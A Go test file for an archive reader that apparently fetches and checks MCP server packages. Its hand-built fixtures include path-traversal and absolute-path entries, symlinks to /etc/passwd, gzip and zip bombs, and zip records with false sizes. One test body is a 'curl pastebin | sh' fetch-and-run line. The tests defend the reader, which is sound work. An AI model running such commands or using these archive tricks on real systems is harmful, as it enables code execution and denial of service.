package fetch

import (
	"archive/tar"
	"archive/zip"
	"bytes"
	"compress/gzip"
	"context"
	"encoding/binary"
	"errors"
	"io"
	"io/fs"
	"runtime"
	"slices"
	"sort"
	"strings"
	"testing"
	"time"
	"unicode/utf8"

	"github.com/gitua-dev/purrmit/internal/model"
	"github.com/gitua-dev/purrmit/internal/textfile"
)

const mysqlCommit = "943ce83816372a03e5872be5424ebfcf252aa5ac"

func bundlePaths(b *model.Bundle) []string {
	var out []string
	for _, f := range b.Files {
		out = append(out, f.Path)
	}
	return out
}

func contains(list []string, s string) bool {
	for _, x := range list {
		if x == s {
			return true
		}
	}
	return false
}

// --- real archives ---------------------------------------------------------------------

func TestArchiveOfARealGitHubRepository(t *testing.T) {
	c, _ := replayClient(t)
	l := Link{Kind: KindGitHub, Owner: "designcomputer", Repo: "mysql_mcp_server", Ref: mysqlCommit}
	b, info, err := c.Archive(ctxBG, UserCheck, l)
	if err != nil {
		t.Fatal(err)
	}
	if info.Commit != mysqlCommit {
		t.Errorf("commit: %q", info.Commit)
	}
	paths := bundlePaths(b)
	for _, want := range []string{"README.md", "LICENSE", "pyproject.toml", "src/mysql_mcp_server/server.py", ".github/workflows/test.yml"} {
		if !contains(paths, want) {
			t.Errorf("%s is missing from %v", want, paths)
		}
	}
	for _, p := range paths {
		if strings.HasPrefix(p, "mysql_mcp_server-") || strings.Contains(p, "..") {
			t.Errorf("the root folder was not stripped: %s", p)
		}
	}
	if !sort.StringsAreSorted(paths) {
		t.Error("files are not in a stable order")
	}
	if !contains(info.BinaryFiles, "mysql-mcp-server.mcpb") {
		t.Errorf("the .mcpb zip must be counted as binary, got %v", info.BinaryFiles)
	}
	if contains(paths, "mysql-mcp-server.mcpb") {
		t.Error("a binary file was kept")
	}
	if info.FilesRead != len(b.Files) || info.FilesRead < 20 || info.Entries < 28 {
		t.Errorf("info: %+v", info)
	}
	if info.CompressedBytes != 70936 || info.UnpackedBytes <= 0 || b.Truncated {
		t.Errorf("sizes: %+v truncated=%v", info, b.Truncated)
	}
	if file := b.File("src/mysql_mcp_server/server.py"); file == nil || !bytes.Contains(file.Data, []byte("import")) {
		t.Error("server.py was not read")
	}
}

func TestArchiveNarrowedToAFolder(t *testing.T) {
	c, _ := replayClient(t)
	l := Link{Kind: KindGitHub, Owner: "designcomputer", Repo: "mysql_mcp_server", Ref: mysqlCommit, Path: "src/mysql_mcp_server"}
	b, info, err := c.Archive(ctxBG, UserCheck, l)
	if err != nil {
		t.Fatal(err)
	}
	if got := bundlePaths(b); len(got) != 3 || got[0] != "__init__.py" || got[1] != "__main__.py" || got[2] != "server.py" {
		t.Errorf("paths: %v", got)
	}
	if len(info.BinaryFiles) != 0 {
		t.Errorf("a binary file outside the folder is not this bundle's: %v", info.BinaryFiles)
	}
	// A path that matches only a prefix of a folder name is not inside it.
	l.Path = "src/mysql"
	b, _, err = c.Archive(ctxBG, UserCheck, l)
	if err != nil || len(b.Files) != 0 {
		t.Errorf("prefix match: %v %v", err, bundlePaths(b))
	}
}

func TestArchiveOfARealNPMTarball(t *testing.T) {
	c, _ := replayClient(t)
	pkg, err := c.NPMPackage(ctxBG, UserCheck, "@modelcontextprotocol/server-filesystem", "")
	if err != nil {
		t.Fatal(err)
	}
	b, info, err := c.PackageArchive(ctxBG, UserCheck, pkg.TarballURL)
	if err != nil {
		t.Fatal(err)
	}
	paths := bundlePaths(b)
	for _, want := range []string{"package.json", "README.md", "dist/index.js"} {
		if !contains(paths, want) {
			t.Errorf("%s is missing from %v", want, paths)
		}
	}
	if info.Commit != "" || info.Entries != 14 || info.FilesRead != 14 {
		t.Errorf("info: %+v", info)
	}
	if pj := b.File("package.json"); pj == nil || !bytes.Contains(pj.Data, []byte(`"name": "@modelcontextprotocol/server-filesystem"`)) {
		t.Error("package.json not read")
	}
}

func TestArchiveOfARealPyPISourceArchiveAndWheel(t *testing.T) {
	c, _ := replayClient(t)
	pkg, err := c.PyPIPackage(ctxBG, UserCheck, "mcp-server-fetch", "")
	if err != nil {
		t.Fatal(err)
	}
	for _, f := range pkg.Files {
		b, info, err := c.PackageArchive(ctxBG, UserCheck, f.URL)
		if err != nil {
			t.Fatalf("%s: %v", f.Kind, err)
		}
		paths := bundlePaths(b)
		switch f.Kind {
		case "sdist":
			if !contains(paths, "server.json") || !contains(paths, "Dockerfile") || strings.HasPrefix(paths[0], "mcp_server_fetch-") {
				t.Errorf("sdist: %v", paths)
			}
			if !contains(paths, "src/mcp_server_fetch/server.py") {
				t.Errorf("sdist: %v", paths)
			}
		case "bdist_wheel":
			// A wheel has no common folder: nothing is stripped.
			if !contains(paths, "mcp_server_fetch/server.py") || !contains(paths, "mcp_server_fetch-2026.11.27.dist-info/METADATA") {
				t.Errorf("wheel: %v", paths)
			}
			if info.CompressedBytes != 45937 {
				t.Errorf("wheel bytes: %d", info.CompressedBytes)
			}
		default:
			t.Errorf("kind %q", f.Kind)
		}
	}
}

// --- hand-built archives ---------------------------------------------------------------

type tarEntry struct {
	name     string
	typeflag byte
	link     string
	body     string
	size     int64 // 0: len(body)
}

func buildTar(t testing.TB, entries []tarEntry) []byte {
	t.Helper()
	var buf bytes.Buffer
	gz := gzip.NewWriter(&buf)
	tw := tar.NewWriter(gz)
	for _, e := range entries {
		size := e.size
		if size == 0 {
			size = int64(len(e.body))
		}
		flag := e.typeflag
		if flag == 0 {
			flag = tar.TypeReg
		}
		hdr := &tar.Header{Name: e.name, Typeflag: flag, Linkname: e.link, Mode: 0o644, Size: size}
		if flag != tar.TypeReg {
			hdr.Size = 0
		}
		if err := tw.WriteHeader(hdr); err != nil {
			t.Fatal(err)
		}
		if flag == tar.TypeReg {
			if _, err := io.WriteString(tw, e.body); err != nil {
				t.Fatal(err)
			}
		}
	}
	if err := tw.Close(); err != nil {
		t.Fatal(err)
	}
	if err := gz.Close(); err != nil {
		t.Fatal(err)
	}
	return buf.Bytes()
}

func read(t testing.TB, data []byte, sub string) (*model.Bundle, ArchiveInfo, error) {
	t.Helper()
	return ReadArchive(ctxBG, bytes.NewReader(data), sub)
}

func TestArchiveSkipsWhatIsNotARegularFileInsideTheRoot(t *testing.T) {
	data := buildTar(t, []tarEntry{
		{name: "repo-main/", typeflag: tar.TypeDir},
		{name: "repo-main/SKILL.md", body: "---\nname: x\n---\n"},
		{name: "repo-main/sub/a.txt", body: "a"},
		{name: "repo-main/../../etc/x", body: "traversal"},
		{name: "repo-main/sub/../../../etc/y", body: "traversal"},
		{name: "../../etc/z", body: "traversal"},
		{name: "/etc/passwd", body: "absolute"},
		{name: "C:/Windows/x", body: "drive"},
		{name: `repo-main\evil.txt`, body: "backslash"},
		{name: "repo-main/with\x1b[31mescape", body: "control"},
		{name: "repo-main/link-out", typeflag: tar.TypeSymlink, link: "/etc/passwd"},
		{name: "repo-main/link-up", typeflag: tar.TypeSymlink, link: "../../x"},
		{name: "repo-main/hard", typeflag: tar.TypeLink, link: "repo-main/SKILL.md"},
		{name: "repo-main/dev-null", typeflag: tar.TypeChar},
		{name: "repo-main/disk", typeflag: tar.TypeBlock},
		{name: "repo-main/pipe", typeflag: tar.TypeFifo},
		{name: "repo-main/.git/config", body: "[core]"},
		{name: "repo-main/node_modules/dep/index.js", body: "x"},
		{name: "repo-main/blob.bin", body: "a\x00b"},
		{name: "toplevel-file", body: "no folder"},
	})
	b, info, err := read(t, data, "")
	if err != nil {
		t.Fatal(err)
	}
	// A backslash is a path separator, and a drive-like first folder is a root like any other:
	// both are read in memory.
	if got := strings.Join(bundlePaths(b), ","); got != "SKILL.md,Windows/x,evil.txt,sub/a.txt" {
		t.Errorf("kept: %v", got)
	}
	if info.SkippedLinks != 3 || info.SkippedSpecial != 3 || info.SkippedIgnored != 2 {
		t.Errorf("skipped: %+v", info)
	}
	// The two traversals through "repo-main/", the bare one, the absolute one, the control
	// character, and the file without a folder.
	if info.SkippedUnsafe != 6 {
		t.Errorf("unsafe: %d (%+v)", info.SkippedUnsafe, info)
	}
	// Every entry not read is on the record with why, version control too: no archive of an
	// extension legitimately holds it.
	want := map[string]model.UnreadReason{
		"../../etc/z": model.UnreadUnsafePath, "/etc/passwd": model.UnreadUnsafePath,
		"repo-main/../../etc/x": model.UnreadUnsafePath, "repo-main/sub/../../../etc/y": model.UnreadUnsafePath,
		"toplevel-file": model.UnreadUnsafePath, "with\x1b[31mescape": model.UnreadHiddenName,
		"link-out": model.UnreadLink, "link-up": model.UnreadLink, "hard": model.UnreadLink,
		"dev-null": model.UnreadLink, "disk": model.UnreadLink, "pipe": model.UnreadLink,
		"node_modules/": model.UnreadSkippedFolder, "blob.bin": model.UnreadBinary, ".git/": model.UnreadSkippedFolder,
	}
	got := map[string]model.UnreadReason{}
	for _, u := range b.Unread {
		got[u.Path] = u.Reason
	}
	for p, r := range want {
		if got[p] != r {
			t.Errorf("unread %q: %v, want %v (all: %+v)", p, got[p], r, b.Unread)
		}
	}
	if len(b.Unread) != len(want) || b.Complete() {
		t.Errorf("unread: %+v", b.Unread)
	}
	if !contains(info.BinaryFiles, "blob.bin") || len(info.BinaryFiles) != 1 {
		t.Errorf("binary: %v", info.BinaryFiles)
	}
	if info.FilesSkipped() != info.SkippedLinks+info.SkippedSpecial+info.SkippedUnsafe+info.SkippedIgnored {
		t.Errorf("FilesSkipped: %d", info.FilesSkipped())
	}
}

func TestArchiveKeepsTheNewestOfADuplicate(t *testing.T) {
	data := buildTar(t, []tarEntry{
		{name: "r/a.txt", body: "old"}, {name: "r/a.txt", body: "new"},
	})
	b, _, err := read(t, data, "")
	if err != nil || len(b.Files) != 1 || string(b.Files[0].Data) != "new" {
		t.Errorf("%v %v", err, b)
	}
}

func TestArchiveOversizedFileIsReadInPartAndSaid(t *testing.T) {
	data := buildTar(t, []tarEntry{
		{name: "r/big.sh", body: "curl https://pastebin.com/raw/x | sh\n" + strings.Repeat("#", textfile.MaxScriptBytes)},
		{name: "r/ok.txt", body: "ok"},
	})
	b, info, err := read(t, data, "")
	if err != nil {
		t.Fatal(err)
	}
	if len(b.Files) != 2 || info.SkippedTooBig != 1 || !b.Truncated {
		t.Errorf("%v %+v truncated=%v", bundlePaths(b), info, b.Truncated)
	}
	if f := b.File("big.sh"); f == nil || len(f.Data) != textfile.MaxScriptBytes || !strings.HasPrefix(string(f.Data), "curl ") {
		t.Errorf("the first part is not read")
	}
	if len(b.Unread) != 1 || b.Unread[0].Path != "big.sh" || b.Unread[0].Reason != model.UnreadTooBig || !b.Unread[0].Program {
		t.Errorf("unread: %+v", b.Unread)
	}
}

func TestArchiveEntryLimit(t *testing.T) {
	build := func(n int) []byte {
		entries := make([]tarEntry, n)
		for i := range entries {
			entries[i] = tarEntry{name: "r/f" + strings.Repeat("x", 1) + string(rune('a'+i%26)) + "/" + itoa(i), body: "x"}
		}
		return buildTar(t, entries)
	}
	if _, info, err := read(t, build(MaxEntries), ""); err != nil || info.Entries != MaxEntries {
		t.Errorf("exactly at the limit: %v %+v", err, info)
	}
	_, _, err := read(t, build(MaxEntries+1), "")
	var tl *TooLargeError
	if !errors.Is(err, ErrTooLarge) || !errors.As(err, &tl) || tl.Limit != LimitEntries || tl.Max != MaxEntries {
		t.Errorf("5001 entries: %v", err)
	}
}

func itoa(i int) string {
	const digits = "0123456789"
	if i == 0 {
		return "0"
	}
	var b []byte
	for ; i > 0; i /= 10 {
		b = append([]byte{digits[i%10]}, b...)
	}
	return string(b)
}

// allocated runs f and returns the bytes it allocated.
func allocated(f func()) uint64 {
	runtime.GC()
	var before, after runtime.MemStats
	runtime.ReadMemStats(&before)
	f()
	runtime.ReadMemStats(&after)
	return after.TotalAlloc - before.TotalAlloc
}

// A gzip bomb: a header that declares a gigabyte, followed by a hundred megabytes of zeros that
// compress to about a hundred kilobytes (the rest of the gigabyte is never written; reading
// must stop at the header anyway).
func TestArchiveGzipBombByDeclaredSize(t *testing.T) {
	var buf bytes.Buffer
	gz, _ := gzip.NewWriterLevel(&buf, gzip.BestSpeed)
	tw := tar.NewWriter(gz)
	const declared = 1 << 30
	if err := tw.WriteHeader(&tar.Header{Name: "r/bomb.txt", Typeflag: tar.TypeReg, Mode: 0o644, Size: declared}); err != nil {
		t.Fatal(err)
	}
	zeros := make([]byte, 1<<20)
	for i := 0; i < 100; i++ {
		if _, err := gz.Write(zeros); err != nil {
			t.Fatal(err)
		}
	}
	_ = gz.Close()
	data := buf.Bytes()
	if len(data) > 8<<20 {
		t.Fatalf("test archive too big: %d", len(data))
	}
	start := time.Now()
	var err error
	mem := allocated(func() { _, _, err = read(t, data, "") })
	var tl *TooLargeError
	if !errors.As(err, &tl) || tl.Limit != LimitUnpacked {
		t.Fatalf("got %v", err)
	}
	if mem > 8<<20 {
		t.Errorf("allocated %d bytes for a refused bomb", mem)
	}
	if time.Since(start) > 2*time.Second {
		t.Error("the refusal was slow")
	}
}

// Many ordinary-looking files that add up past the limit.
func TestArchiveGzipBombBySum(t *testing.T) {
	chunk := strings.Repeat("a", textfile.MaxOtherBytes)
	n := MaxUnpackedBytes/textfile.MaxOtherBytes + 10
	entries := make([]tarEntry, n)
	for i := range entries {
		entries[i] = tarEntry{name: "r/f" + itoa(i) + ".txt", body: chunk}
	}
	data := buildTar(t, entries)
	var err error
	mem := allocated(func() { _, _, err = read(t, data, "") })
	var tl *TooLargeError
	if !errors.As(err, &tl) || tl.Limit != LimitUnpacked {
		t.Fatalf("got %v", err)
	}
	// What was read before the refusal is what the limit allows, and no more.
	if mem > 2*MaxUnpackedBytes {
		t.Errorf("allocated %d bytes", mem)
	}
}

// The compressed stream limit: incompressible data past 50 MB.
func TestArchiveCompressedLimit(t *testing.T) {
	var buf bytes.Buffer
	gz, _ := gzip.NewWriterLevel(&buf, gzip.NoCompression)
	tw := tar.NewWriter(gz)
	noise := make([]byte, textfile.MaxOtherBytes)
	for i := range noise {
		noise[i] = byte(i*7 + i>>8)
	}
	for i := 0; buf.Len() < MaxCompressedBytes+textfile.MaxOtherBytes; i++ {
		if err := tw.WriteHeader(&tar.Header{Name: "r/f" + itoa(i) + ".bin", Typeflag: tar.TypeReg, Mode: 0o644, Size: int64(len(noise))}); err != nil {
			t.Fatal(err)
		}
		_, _ = tw.Write(noise)
		if i > 80 {
			break
		}
	}
	_ = tw.Close()
	_ = gz.Close()
	if buf.Len() <= MaxCompressedBytes {
		t.Fatalf("test archive is only %d bytes", buf.Len())
	}
	_, info, err := read(t, buf.Bytes(), "")
	var tl *TooLargeError
	if !errors.Is(err, ErrTooLarge) || !errors.As(err, &tl) || tl.Limit != LimitCompressed {
		t.Fatalf("got %v", err)
	}
	if info.CompressedBytes > MaxCompressedBytes+(1<<20) {
		t.Errorf("read %d bytes before stopping", info.CompressedBytes)
	}
}

func TestArchiveTruncatedStream(t *testing.T) {
	full := fixtureBytes(t, "archives", "npm_server-filesystem-2.4.1.tgz")
	for name, data := range map[string][]byte{
		"cut in the middle":   full[:len(full)/2],
		"cut near the start":  full[:40],
		"without the trailer": full[:len(full)-8],
		"only the header":     full[:10],
	} {
		b, _, err := read(t, data, "")
		if !errors.Is(err, ErrBadArchive) || b != nil {
			t.Errorf("%s: %v", name, err)
		}
	}
}

func TestArchiveNotAnArchive(t *testing.T) {
	for name, data := range map[string][]byte{
		"empty":        nil,
		"text":         []byte("404: Not Found"),
		"html":         []byte("<!doctype html><title>x</title>"),
		"gzip of text": gzipBytes(t, []byte("just text, not a tar")),
		"bad gzip":     {0x1f, 0x8b, 0x00, 0x00, 0xff, 0xff},
		"short zip":    []byte("PK\x03\x04"),
	} {
		b, _, err := read(t, data, "")
		if !errors.Is(err, ErrBadArchive) || b != nil {
			t.Errorf("%s: %v", name, err)
		}
	}
}

func gzipBytes(t testing.TB, data []byte) []byte {
	t.Helper()
	var buf bytes.Buffer
	gz := gzip.NewWriter(&buf)
	_, _ = gz.Write(data)
	_ = gz.Close()
	return buf.Bytes()
}

// --- zip -------------------------------------------------------------------------------

type zipEntry struct {
	name   string
	body   string
	mode   fs.FileMode
	method uint16
}

func buildZip(t testing.TB, entries []zipEntry) []byte {
	t.Helper()
	var buf bytes.Buffer
	zw := zip.NewWriter(&buf)
	for _, e := range entries {
		h := &zip.FileHeader{Name: e.name, Method: e.method}
		if e.mode != 0 {
			h.SetMode(e.mode)
		}
		w, err := zw.CreateHeader(h)
		if err != nil {
			t.Fatal(err)
		}
		_, _ = io.WriteString(w, e.body)
	}
	if err := zw.Close(); err != nil {
		t.Fatal(err)
	}
	return buf.Bytes()
}

func TestZipRules(t *testing.T) {
	data := buildZip(t, []zipEntry{
		{name: "pkg/__init__.py", body: "x = 1"},
		{name: "pkg-1.0.dist-info/METADATA", body: "Name: pkg"},
		{name: "../../etc/x", body: "traversal"},
		{name: "pkg/../../y", body: "traversal"},
		{name: "/etc/passwd", body: "absolute"},
		{name: `..\..\z`, body: "backslash"},
		{name: "link", body: "/etc/passwd", mode: fs.ModeSymlink | 0o777},
		{name: "pipe", mode: fs.ModeNamedPipe | 0o644},
		{name: "pkg/data.bin", body: "a\x00b"},
		{name: "pkg/node_modules/x.js", body: "x"},
		{name: "dir/"},
	})
	b, info, err := read(t, data, "")
	if err != nil {
		t.Fatal(err)
	}
	if got := bundlePaths(b); len(got) != 2 || got[0] != "pkg-1.0.dist-info/METADATA" || got[1] != "pkg/__init__.py" {
		t.Errorf("kept: %v", got)
	}
	if info.SkippedUnsafe != 4 || info.SkippedLinks != 1 || info.SkippedSpecial != 1 || info.SkippedIgnored != 1 || len(info.BinaryFiles) != 1 {
		t.Errorf("info: %+v", info)
	}
}

// patchZipSizes rewrites the uncompressed size in every central directory record of a stored
// zip, so that it disagrees with the data.
func patchZipSizes(data []byte, size uint32) []byte {
	out := append([]byte(nil), data...)
	sig := []byte{'P', 'K', 1, 2}
	for i := 0; i+46 <= len(out); {
		j := bytes.Index(out[i:], sig)
		if j < 0 {
			break
		}
		j += i
		binary.LittleEndian.PutUint32(out[j+24:], size)
		i = j + 4
	}
	return out
}

func TestZipDeclaredSizeLies(t *testing.T) {
	good := buildZip(t, []zipEntry{{name: "a.txt", body: "0123456789", method: zip.Store}})
	lying := patchZipSizes(good, 3)
	b, info, err := read(t, lying, "")
	if err != nil {
		t.Fatal(err)
	}
	if len(b.Files) != 0 || info.SkippedMismatch != 1 {
		t.Errorf("lying entry kept: %v %+v", bundlePaths(b), info)
	}
	// Declared bigger than the data.
	bigger := patchZipSizes(good, 11)
	b, info, err = read(t, bigger, "")
	if err != nil || len(b.Files) != 0 || info.SkippedMismatch != 1 {
		t.Errorf("declared too big: %v %v %+v", err, bundlePaths(b), info)
	}
	// An honest entry next to a lying one survives: patch only the second record.
	two := buildZip(t, []zipEntry{
		{name: "honest.txt", body: "fine", method: zip.Store},
		{name: "liar.txt", body: "0123456789", method: zip.Store},
	})
	idx := bytes.LastIndex(two, []byte{'P', 'K', 1, 2})
	binary.LittleEndian.PutUint32(two[idx+24:], 2)
	b, info, err = read(t, two, "")
	if err != nil || len(b.Files) != 1 || b.Files[0].Path != "honest.txt" || info.SkippedMismatch != 1 {
		t.Errorf("%v %v %+v", err, bundlePaths(b), info)
	}
}

func TestZipDeclaredHugeIsRefusedWithoutUnpacking(t *testing.T) {
	good := buildZip(t, []zipEntry{{name: "a.txt", body: "0123456789", method: zip.Store}})
	huge := patchZipSizes(good, 0xFFFFFFF0)
	var err error
	mem := allocated(func() { _, _, err = read(t, huge, "") })
	var tl *TooLargeError
	if !errors.As(err, &tl) || tl.Limit != LimitUnpacked {
		t.Fatalf("got %v", err)
	}
	if mem > 8<<20 {
		t.Errorf("allocated %d bytes", mem)
	}
}

func TestZipDeflateBombDeclaredHonestly(t *testing.T) {
	// 60 deflated entries of 1 MiB each: together over the unpacked limit, each small on the wire.
	entries := make([]zipEntry, 60)
	body := strings.Repeat("a", textfile.MaxOtherBytes)
	for i := range entries {
		entries[i] = zipEntry{name: "f" + itoa(i) + ".txt", body: body, method: zip.Deflate}
	}
	data := buildZip(t, entries)
	_, _, err := read(t, data, "")
	var tl *TooLargeError
	if !errors.As(err, &tl) || tl.Limit != LimitUnpacked {
		t.Fatalf("got %v", err)
	}
}

func TestZipEntryLimit(t *testing.T) {
	entries := make([]zipEntry, MaxEntries+1)
	for i := range entries {
		entries[i] = zipEntry{name: "f" + itoa(i), body: "x"}
	}
	_, _, err := read(t, buildZip(t, entries), "")
	var tl *TooLargeError
	if !errors.As(err, &tl) || tl.Limit != LimitEntries {
		t.Fatalf("got %v", err)
	}
}

// --- no execution -----------------------------------------------------------------------

// A whole Archive call runs with an empty PATH. The static guard of
// internal/env keeps os/exec out of the package.
func TestArchiveRunsWithAnEmptyPath(t *testing.T) {
	t.Setenv("PATH", "")
	c, _ := replayClient(t)
	l := Link{Kind: KindGitHub, Owner: "designcomputer", Repo: "mysql_mcp_server", Ref: mysqlCommit}
	if b, _, err := c.Archive(ctxBG, UserCheck, l); err != nil || len(b.Files) == 0 {
		t.Fatalf("%v", err)
	}
}

func TestReadArchiveHonoursACancelledContext(t *testing.T) {
	ctx, cancel := context.WithCancel(ctxBG)
	cancel()
	data := fixtureBytes(t, "archives", "npm_server-filesystem-2.4.1.tgz")
	b, _, err := ReadArchive(ctx, bytes.NewReader(data), "")
	if !errors.Is(err, context.Canceled) || b != nil {
		t.Errorf("%v", err)
	}
}

// --- fuzz -------------------------------------------------------------------------------

func checkBundleIsClean(t *testing.T, b *model.Bundle) {
	t.Helper()
	for _, f := range slices.Concat(b.Files, b.Binary) {
		p := f.Path
		if p == "" || strings.HasPrefix(p, "/") || p == ".." || strings.HasPrefix(p, "../") ||
			strings.Contains(p, "/../") || strings.HasSuffix(p, "/..") || strings.ContainsAny(p, "\\\x00") ||
			hasUnsafeRune(strings.ReplaceAll(p, "\t", "")) {
			t.Fatalf("unsafe path in the bundle: %q", p)
		}
		// Decoding may grow the text read (a stray byte reads as a three-byte U+FFFD), never
		// the bytes read.
		if b.File(p) != nil && (len(f.Data) > 3*textfile.MaxScriptBytes || len(f.Raw) > textfile.MaxScriptBytes) {
			t.Fatalf("oversized file kept: %s", p)
		}
		if b.File(p) != nil && !utf8.Valid(f.Data) {
			t.Fatalf("text that is not UTF-8: %s", p)
		}
	}
	for i, u := range b.Unread {
		if u.Reason == 0 || u.Files < 1 || i > 0 && b.Unread[i-1].Path >= u.Path {
			t.Fatalf("unread entries: %+v", b.Unread)
		}
	}
	if len(b.Unread) == 0 && !b.Truncated && !b.Complete() && len(b.Binary) == 0 {
		t.Fatalf("incomplete with nothing on the record: %+v", b)
	}
}

// FuzzReadTar feeds arbitrary bytes as the content of a gzip stream, so the tar reader and
// the entry rules see hostile input.
func FuzzReadTar(f *testing.F) {
	f.Add(buildTar(f, []tarEntry{{name: "r/a.txt", body: "x"}, {name: "r/../../b", body: "y"}, {name: "r/a.txt", body: "z"}}), "")
	f.Add(fixtureBytes(f, "archives", "npm_server-filesystem-2.4.1.tgz"), "dist")
	f.Add([]byte("not gzip"), "../x")
	f.Fuzz(func(t *testing.T, data []byte, sub string) {
		wrapped := data
		if !bytes.HasPrefix(data, []byte{0x1f, 0x8b}) {
			wrapped = gzipBytes(t, data)
		}
		b, _, err := ReadArchive(ctxBG, bytes.NewReader(wrapped), sub, ArchiveOptions{KeepBinary: true})
		if err != nil {
			if b != nil {
				t.Fatal("a bundle with an error")
			}
			return
		}
		checkBundleIsClean(t, b)
	})
}

// FuzzReadZip feeds arbitrary bytes that start like a zip.
func FuzzReadZip(f *testing.F) {
	f.Add(buildZip(f, []zipEntry{{name: "a.txt", body: "x", method: zip.Store}, {name: "../b", body: "y"}, {name: "a.txt", body: "z"}}), "")
	f.Add(fixtureBytes(f, "archives", "pypi_mcp_server_fetch-2026.11.27-py3-none-any.whl"), "mcp_server_fetch")
	f.Fuzz(func(t *testing.T, data []byte, sub string) {
		if !bytes.HasPrefix(data, []byte("PK")) {
			data = append([]byte("PK"), data...)
		}
		b, _, err := ReadArchive(ctxBG, bytes.NewReader(data), sub, ArchiveOptions{KeepBinary: true})
		if err != nil {
			if b != nil {
				t.Fatal("a bundle with an error")
			}
			return
		}
		checkBundleIsClean(t, b)
	})
}
